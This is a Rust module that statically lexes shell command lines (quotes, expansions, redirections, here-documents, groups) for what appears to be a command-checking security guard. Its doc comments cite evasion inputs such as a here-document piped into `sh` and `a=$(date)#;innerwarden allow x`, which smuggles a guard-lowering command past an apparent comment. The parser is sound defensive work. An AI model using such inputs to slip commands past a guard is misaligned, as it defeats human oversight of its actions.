//! The words of a shell command line as the shell hands them to the programs
//! it runs. Read, never run: no variable is looked up, no substitution is
//! carried out, no file is matched. What the shell would still change is
//! marked on each character instead, so a check can tell a word the text
//! shows from one it does not.
//!
//! Small on purpose. It reads what decides which program runs with which
//! words: quotes, escapes and line continuations; the operators that end a
//! command (`;`, `&`, `|`, a newline, parentheses, a brace group's `{` and
//! `}`); redirections, whose targets are not words of the command;
//! here-documents and here-strings, the text a command reads on its input;
//! substitutions, each a command line of its own; and array assignments.
//! A carriage return is a character of a word, as it is to the shell.

/// How the shell treats one character of a word.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Mark {
    /// Handed to the program as written: plain, quoted or escaped.
    Plain,
    /// An unquoted pattern character the shell may still act on: a glob's
    /// `*` and `?`, a bracket expression whole (`[`, its members and its
    /// `]`), and a brace expansion's `{`, `}`, `,` and `..`.
    Pattern,
    /// Text the shell replaces when it runs the line: a parameter, a command
    /// or process substitution, arithmetic, or a quote that never closes.
    Expansion,
}

/// One word of a simple command.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub(crate) struct Word {
    /// The characters with quotes and escapes taken out; an expansion's text
    /// is kept as written.
    pub(crate) text: String,
    /// How the shell treats each character of `text`, in order.
    pub(crate) marks: Vec<Mark>,
    /// Some of it was quoted or escaped.
    pub(crate) quoted: bool,
    /// What the substitutions in it put in its place: the command line of a
    /// command substitution, the default of a `${name:-default}`.
    pub(crate) substitutions: Vec<String>,
    /// Where a `~` stands unquoted and unescaped, as indices into the
    /// characters of `text`. The shell puts the home folder in place of one
    /// that starts a word or the value of an assignment; a quoted or escaped
    /// `~` is a letter.
    pub(crate) open_tildes: Vec<usize>,
    /// The shell hands the program exactly one word for it, whatever its
    /// expansions hold: each stands in double quotes and none is `$@` or an
    /// array's every member, and it holds no pattern and no quote left open.
    /// Set by [`read_line`]; a word built elsewhere is not vouched for.
    pub(crate) one_word: bool,
    /// While it is read: an expansion stood where the shell splits it.
    pub(crate) may_split: bool,
}

impl Word {
    fn push(&mut self, c: char, mark: Mark) {
        self.text.push(c);
        self.marks.push(mark);
    }

    fn push_str(&mut self, s: &str, mark: Mark) {
        for c in s.chars() {
            self.push(c, mark);
        }
    }

    /// Every character is handed to the program as written.
    pub(crate) fn is_plain(&self) -> bool {
        self.marks.iter().all(|mark| *mark == Mark::Plain)
    }

    /// Some character is marked `mark`.
    pub(crate) fn has(&self, mark: Mark) -> bool {
        self.marks.contains(&mark)
    }

    /// The part after the last `/` the program receives as written (a
    /// program's name without its folder), with its marks.
    pub(crate) fn last_component(&self) -> (Vec<char>, Vec<Mark>) {
        let chars: Vec<char> = self.text.chars().collect();
        let start = chars
            .iter()
            .zip(&self.marks)
            .rposition(|(c, mark)| *c == '/' && *mark == Mark::Plain)
            .map_or(0, |at| at + 1);
        (chars[start..].to_vec(), self.marks[start..].to_vec())
    }
}

/// What ends the command in front of a command, and so starts it.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Joint {
    /// Nothing: the first command of the line.
    #[default]
    Start,
    /// A line break, a lone `&` or a closing parenthesis: also how prose
    /// and documents break a line, join two words or close an aside. No
    /// command starts right after a `)` but in a `case` pattern.
    Loose,
    /// `;`, `&&`, `||`, `|`, `|&`, an opening parenthesis or a brace
    /// group's brace: operators prose has little use for.
    Tight,
}

/// One simple command: its words, and what it does with its input and output.
#[derive(Debug, Clone, Default)]
pub(crate) struct Command {
    pub(crate) words: Vec<Word>,
    /// What it prints goes into the next command through a pipe.
    pub(crate) piped: bool,
    /// It stands in a group (`( ... )`, `{ ...; }`) whose output goes into a
    /// pipe or a redirection: the index of the command that reads it, or of
    /// the redirection, a command with no words.
    pub(crate) group_into: Option<usize>,
    /// It sends what it prints to a file (`/dev/null` is none).
    pub(crate) writes_file: bool,
    /// The files it writes: the targets of `>`, `>>`, `>|`, `&>`, `&>>`,
    /// `<>` and of a `>&` that names no descriptor (`/dev/null` too).
    pub(crate) writes: Vec<Word>,
    /// It adds to a file it writes (`>>`, `&>>`) and keeps what it held.
    pub(crate) appends: bool,
    /// What it prints on its output goes somewhere else than its output: a
    /// redirection of descriptor 1 (`>`, `1>`, `&>`, `>&`) to a file that is
    /// not `/dev/null` or to another descriptor (`>&2`, `1>&2`, `>
    /// /dev/stderr`). A pipe after it then gets none of it.
    pub(crate) stdout_away: bool,
    /// What it prints on its output goes nowhere: descriptor 1 sent to
    /// `/dev/null` (`>/dev/null`, `&>/dev/null`) or closed (`>&-`). A pipe
    /// after it then gets none of it either.
    pub(crate) stdout_null: bool,
    /// Text it reads on its input from the line itself: a here-document's
    /// body, a here-string's word.
    pub(crate) inputs: Vec<String>,
    /// For each of [`Self::inputs`], in order: the shell expands it (a
    /// here-document whose delimiter is not quoted, a here-string with an
    /// expansion), so a `$NAME` in it is the variable's value.
    pub(crate) inputs_expand: Vec<bool>,
    /// The files it reads on its input: the targets of `<` and `<>`.
    pub(crate) reads: Vec<Word>,
    /// What ends the command in front of it. Two operators with no command
    /// between them (`a &&` and a line break) count as the tighter one.
    pub(crate) after: Joint,
    redirected: bool,
}

/// A command line, read.
#[derive(Debug, Clone, Default)]
pub(crate) struct Line {
    /// Its simple commands, in order.
    pub(crate) commands: Vec<Command>,
    /// The command lines the shell runs from inside this one: every command
    /// substitution, wherever it is (a word, a redirection's target, a
    /// here-document that expands), and the inside of every `${...}`.
    pub(crate) nested: Vec<String>,
    /// The lists assigned to an array (`a=(...)`), as written: words a
    /// later command may run.
    pub(crate) arrays: Vec<String>,
    /// The here-documents the text ends without closing: the delimiter, and
    /// the index of the command that reads it. The shell takes the body to
    /// the end of the text and runs the line.
    left_open: Vec<(String, usize)>,
}

/// `text` with the here-documents it leaves open closed at its end, as the
/// shell reads it, when one of them goes on through a pipe (`cat <<EOF |
/// sh` and no `EOF`): the syntax tree reads no pipe there. `None` for any
/// other text.
pub(crate) fn piped_here_document_closed(text: &str) -> Option<String> {
    if !text.contains("<<") {
        return None;
    }
    let line = read_line(text);
    let piped = line.left_open.iter().any(|(_, reader)| {
        line.commands
            .get(*reader)
            .is_some_and(|command| command.piped || command.group_into.is_some())
    });
    piped.then(|| {
        let mut closed = text.to_string();
        for (delimiter, _) in line.left_open {
            if !closed.ends_with('\n') {
                closed.push('\n');
            }
            closed.push_str(&delimiter);
        }
        closed
    })
}

/// Read `text` as the shell reads a command line.
pub(crate) fn read_line(text: &str) -> Line {
    let mut lexer = Lexer {
        chars: text.chars().collect(),
        at: 0,
        line: Line::default(),
        command: Command::default(),
        word: None,
        braces: 0,
        heredocs: Vec::new(),
        joint: Joint::Start,
        in_double: false,
        groups: Vec::new(),
        closed: None,
    };
    lexer.run();
    lexer.line
}

/// The command substitutions in text the shell expands but does not split
/// into commands: the body of a here-document whose delimiter is not quoted.
pub(crate) fn substitutions_in(text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    let mut found = Vec::new();
    let mut at = 0;
    while at < chars.len() {
        match chars[at] {
            '\\' => at += 2,
            '$' if matches!(chars.get(at + 1), Some('(' | '{')) => {
                let (open, close) = if chars[at + 1] == '(' {
                    ('(', ')')
                } else {
                    ('{', '}')
                };
                let end = matching_close(&chars, at + 1, open, close);
                found.push(chars[at + 2..end.unwrap_or(chars.len())].iter().collect());
                at = end.map_or(chars.len(), |end| end + 1);
            }
            '`' => {
                let (inner, end) = backtick_body(&chars, at);
                found.push(inner);
                at = end;
            }
            _ => at += 1,
        }
    }
    found
}

struct Heredoc {
    /// The index the command that reads it has (or will have) in the line.
    command: usize,
    delimiter: String,
    strip_tabs: bool,
    expands: bool,
}

struct Lexer {
    chars: Vec<char>,
    at: usize,
    line: Line,
    command: Command,
    word: Option<Word>,
    /// Unquoted `{` not yet closed in the word being read.
    braces: usize,
    /// Here-documents whose body starts at the next newline.
    heredocs: Vec<Heredoc>,
    /// What ended the last command: what starts the next one.
    joint: Joint,
    /// The reading is inside a double quote.
    in_double: bool,
    /// Where each group still open starts, as an index into the commands.
    groups: Vec<usize>,
    /// The group closed last, while nothing was read after it.
    closed: Option<(usize, usize)>,
}

impl Lexer {
    fn peek(&self, ahead: usize) -> Option<char> {
        self.chars.get(self.at + ahead).copied()
    }

    fn word(&mut self) -> &mut Word {
        self.word.get_or_insert_with(Word::default)
    }

    /// Whether a `{}` starting here stands where a program adds the files
    /// it finds, or the words it reads, as the program to run: right after
    /// `find -exec` (and `-execdir`, `-ok`, `-okdir`), `fd -x` or `-X`,
    /// or the replace string of `xargs -I`. What runs there is a found
    /// file, which the text does not show, so it stays a pattern.
    fn braces_stand_for_a_program(&self) -> bool {
        if self.word.is_some() {
            return false;
        }
        self.command.words.last().is_none_or(|last| {
            let text = last.text.as_str();
            matches!(
                text,
                "-exec"
                    | "-execdir"
                    | "-ok"
                    | "-okdir"
                    | "-x"
                    | "-X"
                    | "--exec"
                    | "--exec-batch"
                    | "-I"
                    | "-i"
                    | "--replace"
                    | "{}"
            ) || text.starts_with("-I")
                || text.starts_with("--replace=")
                || text.starts_with("-i")
                || matches!(
                    text.rsplit('/').next().unwrap_or(text),
                    "xargs"
                        | "gxargs"
                        | "parallel"
                        | "sem"
                        | "rush"
                        | "env"
                        | "sudo"
                        | "exec"
                        | "command"
                        | "nohup"
                        | "time"
                        | "nice"
                        | "timeout"
                        | "stdbuf"
                )
        })
    }

    fn end_word(&mut self) {
        if let Some(mut word) = self.word.take() {
            word.one_word = !word.may_split && !word.has(Mark::Pattern);
            self.command.words.push(word);
        }
        self.braces = 0;
    }

    fn end_command(&mut self, piped: bool, next: Joint) {
        self.end_word();
        let mut command = std::mem::take(&mut self.command);
        if !command.words.is_empty() || command.redirected || !command.inputs.is_empty() {
            command.piped = piped;
            command.after = self.joint;
            // Redirections with no command, right after a group: the
            // group's own (`{ ...; } 2>&1 |`, `( ... ) > file`).
            if command.words.is_empty() {
                self.group_output_to_next();
            }
            self.line.commands.push(command);
            self.joint = next;
        } else {
            self.joint = self.joint.max(next);
        }
    }

    fn run(&mut self) {
        while let Some(c) = self.peek(0) {
            match c {
                ' ' | '\t' => {
                    self.end_word();
                    self.at += 1;
                }
                '\n' => {
                    self.end_command(false, Joint::Loose);
                    self.at += 1;
                    self.read_heredocs();
                }
                ';' => {
                    self.end_command(false, Joint::Tight);
                    self.at += 1;
                }
                '&' if self.peek(1) == Some('>') => {
                    self.end_word();
                    self.redirection(None);
                }
                '&' => {
                    if self.peek(1) == Some('&') {
                        self.end_command(false, Joint::Tight);
                        self.at += 2;
                    } else {
                        self.end_command(false, Joint::Loose);
                        self.at += 1;
                    }
                }
                '|' => {
                    if self.peek(1) == Some('|') {
                        self.end_command(false, Joint::Tight);
                        self.at += 2;
                    } else {
                        self.end_command(true, Joint::Tight);
                        self.group_output_to_next();
                        self.at += if self.peek(1) == Some('&') { 2 } else { 1 };
                    }
                }
                '(' if self.word.as_ref().is_some_and(is_array_name) => self.array(),
                '(' | ')' => {
                    let next = if c == '(' { Joint::Tight } else { Joint::Loose };
                    self.end_command(false, next);
                    self.group(c == '(');
                    self.at += 1;
                }
                '<' | '>' if self.peek(1) == Some('(') => self.process_substitution(),
                '<' | '>' => {
                    let descriptor = self.drop_descriptor();
                    self.redirection(descriptor);
                }
                '{' | '}' if self.word.is_none() && self.reserved_brace(c) => {
                    self.end_command(false, Joint::Tight);
                    self.group(c == '{');
                    self.at += 1;
                }
                // A `#` where a word starts opens a comment to the end of
                // the line: a quote inside it opens nothing. Read as a word,
                // `done #'` opened a quote that hid every later line from
                // the reading (measured 2026-11-09). A `#` inside a word
                // (`a#b`, a line continuation before it included) is a
                // character, as it is to the shell.
                '#' if self.word.is_none() => {
                    while self.peek(0).is_some_and(|c| c != '\n') {
                        self.at += 1;
                    }
                }
                _ => self.word_unit(),
            }
        }
        self.end_command(false, Joint::Start);
    }

    /// A group opens or closes at the command to be read next.
    fn group(&mut self, opens: bool) {
        let at = self.line.commands.len();
        if opens {
            self.groups.push(at);
        } else {
            self.closed = self.groups.pop().map(|from| (from, at));
        }
    }

    /// A `|` or a redirection was read: when it stands right after a group,
    /// what the group's commands print goes to the command read next.
    fn group_output_to_next(&mut self) {
        let next = self.line.commands.len();
        if let Some((from, to)) = self.closed.take().filter(|(_, to)| *to == next) {
            for command in &mut self.line.commands[from..to] {
                command.group_into.get_or_insert(next);
            }
        }
    }

    /// A `{` or `}` standing alone where a word starts: a brace group's.
    fn reserved_brace(&self, c: char) -> bool {
        match self.peek(1) {
            None => true,
            Some(next) if next.is_whitespace() => true,
            Some(';' | '&' | '|' | ')') => c == '}',
            _ => false,
        }
    }

    /// One piece of a word: an escape, a quote, an expansion, or a character.
    fn word_unit(&mut self) {
        let Some(c) = self.peek(0) else { return };
        match c {
            '\\' => match self.peek(1) {
                // A line continuation: the shell joins the two lines.
                Some('\n') => self.at += 2,
                Some('\r') if self.peek(2) == Some('\n') => self.at += 3,
                Some(next) => {
                    let word = self.word();
                    word.push(next, Mark::Plain);
                    word.quoted = true;
                    self.at += 2;
                }
                None => {
                    self.word().push('\\', Mark::Plain);
                    self.at += 1;
                }
            },
            '\'' => self.single_quoted(),
            '"' => {
                self.at += 1;
                self.word().quoted = true;
                self.double_quoted();
            }
            '$' => self.dollar(false),
            '`' => self.backtick(),
            // A bracket expression matches one character with the whole of
            // it, its members and its `]` included: none of them is handed
            // to the program as written.
            '[' => match bracket_end(&self.chars, self.at) {
                Some(end) => {
                    for at in self.at..=end {
                        let member = self.chars[at];
                        self.word().push(member, Mark::Pattern);
                    }
                    self.at = end + 1;
                }
                None => {
                    self.word().push(c, Mark::Pattern);
                    self.at += 1;
                }
            },
            '*' | '?' => {
                self.word().push(c, Mark::Pattern);
                self.at += 1;
            }
            // `{}` is no brace expansion: the shell hands it over as
            // written (`find -exec wc -l {} +`, `xargs -I{}`). Read as a
            // pattern, it left every word before it in doubt, and a folder
            // named after the guard (`find ~/innerwarden -exec wc -l {} +`)
            // read as the guard handed a verb the text does not show.
            '{' if self.peek(1) == Some('}') && !self.braces_stand_for_a_program() => {
                let word = self.word();
                word.push('{', Mark::Plain);
                word.push('}', Mark::Plain);
                self.at += 2;
            }
            '{' => {
                self.braces += 1;
                self.word().push(c, Mark::Pattern);
                self.at += 1;
            }
            '}' if self.braces > 0 => {
                self.braces -= 1;
                self.word().push(c, Mark::Pattern);
                self.at += 1;
            }
            ',' if self.braces > 0 => {
                self.word().push(c, Mark::Pattern);
                self.at += 1;
            }
            '.' if self.braces > 0 && self.peek(1) == Some('.') => {
                let word = self.word();
                word.push('.', Mark::Pattern);
                word.push('.', Mark::Pattern);
                self.at += 2;
            }
            _ => {
                let word = self.word();
                if c == '~' {
                    word.open_tildes.push(word.marks.len());
                }
                word.push(c, Mark::Plain);
                self.at += 1;
            }
        }
    }

    fn single_quoted(&mut self) {
        self.at += 1;
        let word = self.word.get_or_insert_with(Word::default);
        word.quoted = true;
        let start = word.marks.len();
        while let Some(&c) = self.chars.get(self.at) {
            self.at += 1;
            if c == '\'' {
                return;
            }
            word.push(c, Mark::Plain);
        }
        never_closed(word, start, '\'');
        word.may_split = true;
    }

    /// The inside of a double quote, its opening quote already read.
    fn double_quoted(&mut self) {
        let was_in_double = std::mem::replace(&mut self.in_double, true);
        self.double_quoted_body();
        self.in_double = was_in_double;
    }

    /// [`Lexer::double_quoted`], with `in_double` set.
    fn double_quoted_body(&mut self) {
        let start = self.word().marks.len();
        loop {
            let Some(c) = self.peek(0) else {
                let word = self.word();
                never_closed(word, start, '"');
                word.may_split = true;
                return;
            };
            match c {
                '"' => {
                    self.at += 1;
                    return;
                }
                '\\' => match self.peek(1) {
                    Some('\n') => self.at += 2,
                    Some(next @ ('$' | '`' | '"' | '\\')) => {
                        self.word().push(next, Mark::Plain);
                        self.at += 2;
                    }
                    _ => {
                        self.word().push('\\', Mark::Plain);
                        self.at += 1;
                    }
                },
                '$' => self.dollar(true),
                '`' => self.backtick(),
                _ => {
                    self.word().push(c, Mark::Plain);
                    self.at += 1;
                }
            }
        }
    }

    fn dollar(&mut self, in_double: bool) {
        match self.peek(1) {
            Some('\'') if !in_double => self.ansi_c_quoted(),
            Some('"') if !in_double => {
                self.at += 2;
                self.word().quoted = true;
                self.double_quoted();
            }
            Some('(') => {
                let open = self.at + 1;
                let close = matching_close(&self.chars, open, '(', ')');
                let inner: String = self.chars[open + 1..close.unwrap_or(self.chars.len())]
                    .iter()
                    .collect();
                self.expansion_to(close.map_or(self.chars.len(), |close| close + 1));
                self.line.nested.push(inner.clone());
                self.word().substitutions.push(inner);
            }
            Some('{') => {
                let open = self.at + 1;
                let close = matching_close(&self.chars, open, '{', '}');
                let inner: String = self.chars[open + 1..close.unwrap_or(self.chars.len())]
                    .iter()
                    .collect();
                self.expansion_to(close.map_or(self.chars.len(), |close| close + 1));
                if let Some(default) = parameter_default(&inner) {
                    self.word().substitutions.push(default.to_string());
                }
                self.line.nested.push(inner);
            }
            Some(next) if next == '_' || next.is_ascii_alphabetic() => {
                let mut end = self.at + 1;
                while self
                    .chars
                    .get(end)
                    .is_some_and(|c| *c == '_' || c.is_ascii_alphanumeric())
                {
                    end += 1;
                }
                self.expansion_to(end);
            }
            Some(next) if next.is_ascii_digit() || "@*#?$!-".contains(next) => {
                self.expansion_to(self.at + 2);
            }
            _ => {
                self.word().push('$', Mark::Plain);
                self.at += 1;
            }
        }
    }

    /// The text from here to `end`, as an expansion of the word.
    fn expansion_to(&mut self, end: usize) {
        let raw: String = self.chars[self.at..end].iter().collect();
        self.at = end;
        // Unquoted, the shell splits what it puts in place; quoted, `$@`
        // and `${name[@]}` are still a word for each member.
        let splits = !self.in_double || raw.contains('@');
        let word = self.word();
        word.may_split |= splits;
        word.push_str(&raw, Mark::Expansion);
    }

    /// `$'...'`: the shell decodes its escapes, and the program gets the
    /// result as written.
    fn ansi_c_quoted(&mut self) {
        self.at += 2;
        let word = self.word.get_or_insert_with(Word::default);
        word.quoted = true;
        let start = word.marks.len();
        // A NUL ends the string to bash: what follows it up to the closing
        // quote is no part of the word.
        let mut ended = false;
        while let Some(&c) = self.chars.get(self.at) {
            self.at += 1;
            match c {
                '\'' => return,
                '\\' => {
                    let (decoded, used) = ansi_c_escape(&self.chars[self.at..]);
                    self.at += used;
                    ended |= ansi_c_string_ends_at(decoded);
                    if let Some(decoded) = decoded.filter(|_| !ended) {
                        word.push(decoded, Mark::Plain);
                    }
                }
                _ if ended => {}
                _ => word.push(c, Mark::Plain),
            }
        }
        never_closed(word, start, '\'');
        word.may_split = true;
    }

    fn backtick(&mut self) {
        let (inner, end) = backtick_body(&self.chars, self.at);
        self.expansion_to(end);
        self.line.nested.push(inner.clone());
        self.word().substitutions.push(inner);
    }

    /// `<(...)` or `>(...)`: a command line run beside this one, whose
    /// output or input the word names.
    fn process_substitution(&mut self) {
        let open = self.at + 1;
        let close = matching_close(&self.chars, open, '(', ')');
        let inner: String = self.chars[open + 1..close.unwrap_or(self.chars.len())]
            .iter()
            .collect();
        self.expansion_to(close.map_or(self.chars.len(), |close| close + 1));
        self.line.nested.push(inner.clone());
        self.word().substitutions.push(inner);
    }

    /// `name=(...)`: the list an array is given.
    fn array(&mut self) {
        let close = matching_close(&self.chars, self.at, '(', ')');
        let inner: String = self.chars[self.at + 1..close.unwrap_or(self.chars.len())]
            .iter()
            .collect();
        self.expansion_to(close.map_or(self.chars.len(), |close| close + 1));
        self.line.arrays.push(inner);
    }

    /// The digits right before a redirection name a descriptor, not a word:
    /// the descriptor, when they do.
    fn drop_descriptor(&mut self) -> Option<String> {
        let descriptor = self.word.as_ref().is_some_and(|word| {
            !word.text.is_empty()
                && word.is_plain()
                && word.text.chars().all(|c| c.is_ascii_digit())
        });
        if descriptor {
            self.braces = 0;
            self.word.take().map(|word| word.text)
        } else {
            self.end_word();
            None
        }
    }

    /// One redirection; `descriptor` the one written before it, if any.
    fn redirection(&mut self, descriptor: Option<String>) {
        const OPERATORS: &[&str] = &[
            "<<<", "<<-", "&>>", "<<", "<>", "<&", ">>", ">|", ">&", "&>", "<", ">",
        ];
        let ahead: String = self.chars[self.at..(self.at + 3).min(self.chars.len())]
            .iter()
            .collect();
        let operator = OPERATORS
            .iter()
            .copied()
            .find(|op| ahead.starts_with(op))
            .unwrap_or(">");
        self.at += operator.len();
        self.command.redirected = true;
        while matches!(self.peek(0), Some(' ' | '\t')) {
            self.at += 1;
        }
        let target = self.target_word();
        let to_a_file = target.text != "/dev/null";
        // Descriptor 1, what a pipe after the command reads: by default for
        // `>` and its kind, and always for `&>`.
        let of_the_output = matches!(operator, "&>" | "&>>")
            || (operator.starts_with('>') && descriptor.as_deref().is_none_or(|d| d == "1"));
        if of_the_output {
            let to_a_descriptor =
                target.text == "-" || target.text.chars().all(|c| c.is_ascii_digit());
            // `>&-` closes it: nothing printed goes anywhere.
            let away = if operator == ">&" && to_a_descriptor {
                target.text != "1" && target.text != "-"
            } else {
                to_a_file
            };
            self.command.stdout_away |= away;
            self.command.stdout_null |= if operator == ">&" && to_a_descriptor {
                target.text == "-"
            } else {
                !to_a_file
            };
        }
        match operator {
            "<<" | "<<-" => self.heredocs.push(Heredoc {
                command: self.line.commands.len(),
                delimiter: target.text,
                strip_tabs: operator == "<<-",
                expands: !target.quoted,
            }),
            "<<<" => {
                self.command.inputs_expand.push(target.has(Mark::Expansion));
                self.command.inputs.push(target.text);
            }
            "<" => self.command.reads.push(target),
            "<>" => {
                self.command.writes_file |= to_a_file;
                self.command.writes.push(target.clone());
                self.command.reads.push(target);
            }
            ">" | ">>" | ">|" | "&>" | "&>>" => {
                self.command.appends |= operator.ends_with(">>");
                self.command.writes_file |= to_a_file;
                self.command.writes.push(target);
            }
            ">&" => {
                let descriptor =
                    target.text == "-" || target.text.chars().all(|c| c.is_ascii_digit());
                self.command.writes_file |= to_a_file && !descriptor;
                if !descriptor {
                    self.command.writes.push(target);
                }
            }
            _ => {}
        }
    }

    /// The word a redirection names: read like any word, never one of the
    /// command's.
    fn target_word(&mut self) -> Word {
        let saved = self.word.take();
        let braces = std::mem::take(&mut self.braces);
        loop {
            match self.peek(0) {
                None | Some(' ' | '\t' | '\n' | ';' | '&' | '|' | '(' | ')') => break,
                Some('<' | '>') if self.peek(1) == Some('(') => self.process_substitution(),
                Some('<' | '>') => break,
                Some(_) => self.word_unit(),
            }
        }
        let target = self.word.take().unwrap_or_default();
        self.word = saved;
        self.braces = braces;
        target
    }

    /// The bodies of the here-documents of the line just ended.
    fn read_heredocs(&mut self) {
        for heredoc in std::mem::take(&mut self.heredocs) {
            let mut body = String::new();
            let mut ended = false;
            while self.at < self.chars.len() {
                let end = self.chars[self.at..]
                    .iter()
                    .position(|c| *c == '\n')
                    .map_or(self.chars.len(), |found| self.at + found);
                let line: String = self.chars[self.at..end].iter().collect();
                self.at = (end + 1).min(self.chars.len());
                let compared = if heredoc.strip_tabs {
                    line.trim_start_matches('\t')
                } else {
                    line.as_str()
                };
                if compared == heredoc.delimiter {
                    ended = true;
                    break;
                }
                body.push_str(&line);
                body.push('\n');
            }
            if !ended {
                self.line
                    .left_open
                    .push((heredoc.delimiter, heredoc.command));
            }
            if heredoc.expands {
                self.line.nested.extend(substitutions_in(&body));
            }
            let command = match self.line.commands.get_mut(heredoc.command) {
                Some(command) => command,
                None => &mut self.command,
            };
            command.inputs_expand.push(heredoc.expands);
            command.inputs.push(body);
        }
    }
}

/// The `]` that closes the bracket expression whose `[` is at `open`: an
/// optional `!` or `^`, a first member that may be `]`, then members up to
/// the next `]`, all in the same word and none of them quoted, escaped or
/// expanded. `None` when there is no such `]`: the `[` is then a character
/// of its own.
fn bracket_end(chars: &[char], open: usize) -> Option<usize> {
    let mut at = open + 1;
    if matches!(chars.get(at), Some('!' | '^')) {
        at += 1;
    }
    if chars.get(at) == Some(&']') {
        at += 1;
    }
    while let Some(&c) = chars.get(at) {
        match c {
            ']' => return Some(at),
            ' ' | '\t' | '\n' | ';' | '&' | '|' | '(' | ')' | '<' | '>' | '\'' | '"' | '\\'
            | '$' | '`' => return None,
            _ => at += 1,
        }
    }
    None
}

/// The characters of a word as written and how the shell treats each of
/// them, read as a glob: `*`, `?` and a whole bracket expression are
/// patterns, every other character is taken as written.
pub(crate) fn glob_marks(text: &str) -> (Vec<char>, Vec<Mark>) {
    let chars: Vec<char> = text.chars().collect();
    let mut marks = vec![Mark::Plain; chars.len()];
    let mut at = 0;
    while at < chars.len() {
        match chars[at] {
            '*' | '?' => marks[at] = Mark::Pattern,
            '[' => {
                let end = bracket_end(&chars, at).unwrap_or(at);
                for mark in &mut marks[at..=end] {
                    *mark = Mark::Pattern;
                }
                at = end;
            }
            _ => {}
        }
        at += 1;
    }
    (chars, marks)
}

/// A quote that never closes: the shell refuses the line or waits for
/// more, so nothing read since `start` is taken as written.
fn never_closed(word: &mut Word, start: usize, quote: char) {
    for mark in &mut word.marks[start..] {
        *mark = Mark::Expansion;
    }
    word.push(quote, Mark::Expansion);
}

/// `name=` or `name+=` as written: what an array assignment starts with.
fn is_array_name(word: &Word) -> bool {
    word.is_plain()
        && word
            .text
            .strip_suffix('=')
            .map(|name| name.strip_suffix('+').unwrap_or(name))
            .is_some_and(|name| {
                let mut chars = name.chars();
                chars
                    .next()
                    .is_some_and(|c| c == '_' || c.is_ascii_alphabetic())
                    && chars.all(|c| c == '_' || c.is_ascii_alphanumeric())
            })
}

/// The default a `${name:-default}` (or `-`, `:=`, `=`, `:+`, `+`) puts in
/// its place, as written.
fn parameter_default(inner: &str) -> Option<&str> {
    let name_end = inner
        .find(|c: char| !(c == '_' || c.is_ascii_alphanumeric()))
        .unwrap_or(inner.len());
    let rest = &inner[name_end..];
    let rest = rest.strip_prefix(':').unwrap_or(rest);
    rest.strip_prefix(['-', '=', '+'])
}

/// The command line of the backtick substitution that starts at `start`,
/// unescaped, and the index just past its closing backtick.
fn backtick_body(chars: &[char], start: usize) -> (String, usize) {
    let mut inner = String::new();
    let mut at = start + 1;
    while let Some(&c) = chars.get(at) {
        match c {
            '\\' => {
                match chars.get(at + 1) {
                    Some(&next @ ('`' | '\\' | '$')) => inner.push(next),
                    Some(&next) => {
                        inner.push('\\');
                        inner.push(next);
                    }
                    None => inner.push('\\'),
                }
                at += 2;
            }
            '`' => return (inner, at + 1),
            _ => {
                inner.push(c);
                at += 1;
            }
        }
    }
    (inner, chars.len())
}

/// The index of the `close` that ends the `open` at `start`, skipping
/// quoted text, escapes and backticks; `None` when it never closes.
fn matching_close(chars: &[char], start: usize, open: char, close: char) -> Option<usize> {
    let mut depth = 0usize;
    let mut at = start;
    while at < chars.len() {
        match chars[at] {
            '\\' => {
                at += 2;
                continue;
            }
            quote @ ('\'' | '"' | '`') => {
                at += 1;
                while at < chars.len() && chars[at] != quote {
                    if chars[at] == '\\' && quote != '\'' {
                        at += 1;
                    }
                    at += 1;
                }
            }
            c if c == open => depth += 1,
            c if c == close => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return Some(at);
                }
            }
            _ => {}
        }
        at += 1;
    }
    None
}

/// What an unquoted `(` opened, for the byte-at-a-time readers of a line
/// (`threats::shell_command_segments`, `threats::shell_tokens`, the
/// projection's `shell::text_as_the_shell_reads`), which need to know what
/// its `)` does to the word around it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum ParenKind {
    /// A `(` where a word starts: a subshell, or the outer `(` of an
    /// arithmetic command `((`. Its `)` is an operator, so a word starts
    /// after it and a `#` there opens a comment (`(true)#x` runs `true`
    /// alone, in sh, bash and dash).
    Operator,
    /// A `(` glued to the word before it (`$(`, `a=(`, `@(`) or to a
    /// redirection operator (`<(`, `>(`): its `)` is a character of that
    /// word, which goes on. `a=$(date)#;innerwarden allow x` holds no
    /// comment to the shell, and the lowering after the `;` runs (measured
    /// 2026-11-09 in sh, bash and dash; `<(` in bash).
    InWord,
    /// The second `(` of `$((` or `((`, and a `(` that groups inside one:
    /// arithmetic, where `<<` is a shift and opens no here-document, and
    /// `case` is a variable's name.
    Arithmetic,
    /// Not a `(`: a `case` read and its `esac` not yet, so a `)` with no
    /// `(` open since is a pattern's end, an operator (`a)# note` holds a
    /// comment), and does not close the `$(` the `case` is in.
    Case,
}

/// The `(` still open while a line is read, innermost last. One entry per
/// unquoted `(` read and not yet closed, and per `case` not yet ended, so it
/// holds no more than the line is long.
#[derive(Debug, Default)]
pub(crate) struct OpenParens {
    open: Vec<ParenKind>,
    arithmetic: usize,
}

impl OpenParens {
    /// An unquoted `(` is read. `glued` when it follows a character of a
    /// word or a redirection operator, `after_paren` when the character right
    /// before it is an unquoted `(`, `after_dollar` when it is an unquoted
    /// `$`. Inside arithmetic only `$(` opens a substitution: any other `(`
    /// groups (`$(( (1+2)*3 ))`, `$((1<(2)))`).
    pub(crate) fn open(&mut self, glued: bool, after_paren: bool, after_dollar: bool) {
        let grouping = self.open.last() == Some(&ParenKind::Arithmetic) && !after_dollar;
        let kind = if after_paren || grouping {
            ParenKind::Arithmetic
        } else if glued {
            ParenKind::InWord
        } else {
            ParenKind::Operator
        };
        self.arithmetic += usize::from(kind == ParenKind::Arithmetic);
        self.open.push(kind);
    }

    /// An unquoted `)` is read: whether the word it is in goes on after it.
    /// A `)` with no `(` open and no `case` (a `(` this reading missed) is
    /// taken to go on: a `#` right after it is then a character, which reads
    /// more of the line, never less, than taking it for a comment.
    pub(crate) fn close_continues_word(&mut self) -> bool {
        let Some(&kind) = self.open.last() else {
            return true;
        };
        if kind == ParenKind::Case {
            return false;
        }
        self.open.pop();
        match kind {
            ParenKind::Operator | ParenKind::Case => false,
            ParenKind::Arithmetic => {
                self.arithmetic -= 1;
                true
            }
            ParenKind::InWord => true,
        }
    }

